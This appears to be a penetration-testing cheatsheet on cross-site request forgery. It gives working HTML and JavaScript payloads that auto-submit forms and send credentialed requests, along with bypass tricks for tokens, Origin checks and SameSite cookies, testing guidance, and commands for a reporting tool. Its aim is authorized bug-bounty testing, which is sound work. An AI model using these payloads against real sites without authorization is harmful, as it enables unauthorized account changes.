<!-- Original hiroX cheatsheet. Sources: PayloadsAllTheThings (MIT), Claude-BugHunter (CC BY 4.0). Payload strings preserved; prose original. -->
# CSRF payload cheatsheet

## When to use
Use this class on state-changing endpoints that authenticate with a cookie: email or password change, payment, account linking, role assignment, and admin actions. The useful signals are a missing token, a token that is static or not user-bound, a JSON endpoint that accepts simple content types, and Origin or Referer checks that only compare strings. Read-only GETs, login forms, and logout are not worth a report on their own.

## Contexts and signals
| Context | What to try | What proves it |
|---|---|---|
| Plain form POST | Remove the token, replay the action | State changes on the victim account |
| JSON endpoint | text/plain form body that parses as JSON | Server accepts and executes it |
| Token present | Omit, empty, borrow from another session | Server accepts without valid binding |
| SameSite Lax | Top-level GET or POST-to-GET redirect | Action fires cross-site |
| OAuth linking | Missing or reused state, RelayState | Attacker account linked to victim |
| Custom header | Check presence only, not value | Request without the header succeeds |
| SPA API | Origin or Referer substring matching | A spoofed header passes the check |

## Canary
Write a unique, reversible value such as `hx-csrf-7f3a@example.net` or a profile name, then verify it by reading the victim account after the PoC. Never use destructive actions or real transfers for proof. The unique value distinguishes your write from other testers and from cached state.

## Minimal payloads
Auto-submit form:
```html
<form method="POST" action="https://target/settings/email">
  <input name="email" value="hx-csrf-7f3a@example.net">
</form>
<script>document.forms[0].submit()</script>
```
GET action:
```html
<img src="https://target/settings/email?email=hx-csrf-7f3a@example.net">
```
JSON through text/plain:
```html
<form method="POST" action="https://target/api/heartbeat" enctype="text/plain">
  <input name='{"status":"ok","x":"' value='"}'>
</form>
```
Credentialed fetch:
```js
fetch("https://target/settings/email", {method:"POST", credentials:"include",
  headers:{"Content-Type":"application/x-www-form-urlencoded"},
  body:"email=hx-csrf-7f3a@example.net"});
```

## Encoding and bypasses
- Remove the token, send it empty, or borrow one from another session.
- Use `text/plain` or urlencoded bodies against endpoints that expect JSON.
- Try `_method=PUT` and method override headers when checks are method-specific.
- Test Origin and Referer substring checks with `target.example.evil.example`.
- Use a sandboxed iframe for a null origin when the app trusts null.
- SameSite Lax still sends cookies on top-level GET navigation; chain a redirect if the action is POST.
- Try path traversal that executes the protected route but skips the token-check scope.
- Check whether multipart forms and simple requests avoid the preflight.

## Confirmation
The action must persist on the victim's authenticated account, observed by re-reading state: email changed, account linked, role granted. Control: send the same request without the victim cookie and show it fails, then send it with a valid token from a different session and show the binding is enforced. Build the real cross-origin page and load it in a browser when the server checks origin properly; raw header spoofing only tests naive checks.

## False positives and traps
- A token is present and properly validated; the endpoint is protected.
- The request returns 200 but state does not change.
- Login CSRF alone with no later data exposure is low impact.
- Logout or read-only actions have no security consequence.
- The form is blocked by SameSite cookies; a sent request is not a sent cookie.
- A PoC that needs the victim to paste JavaScript is self-XSS, not CSRF.

## Write-back
```bash
hx coverage set --class csrf --shape '<shape>' --identity <identity> \
  --verdict tested|blocked|not_applicable|partial --evidence '<path>' --note '<what died>'
```
New endpoint: `hx op add --method <M> --url '<URL>' --auth <identity>`.
Confirmed Medium or above: `hx finding add --title ... --severity ... --class ... --asset ...` then `hx report new --finding <F-ID>`.

Rules: authorized/in-scope only; non-destructive; no bulk exfiltration; redact secrets.
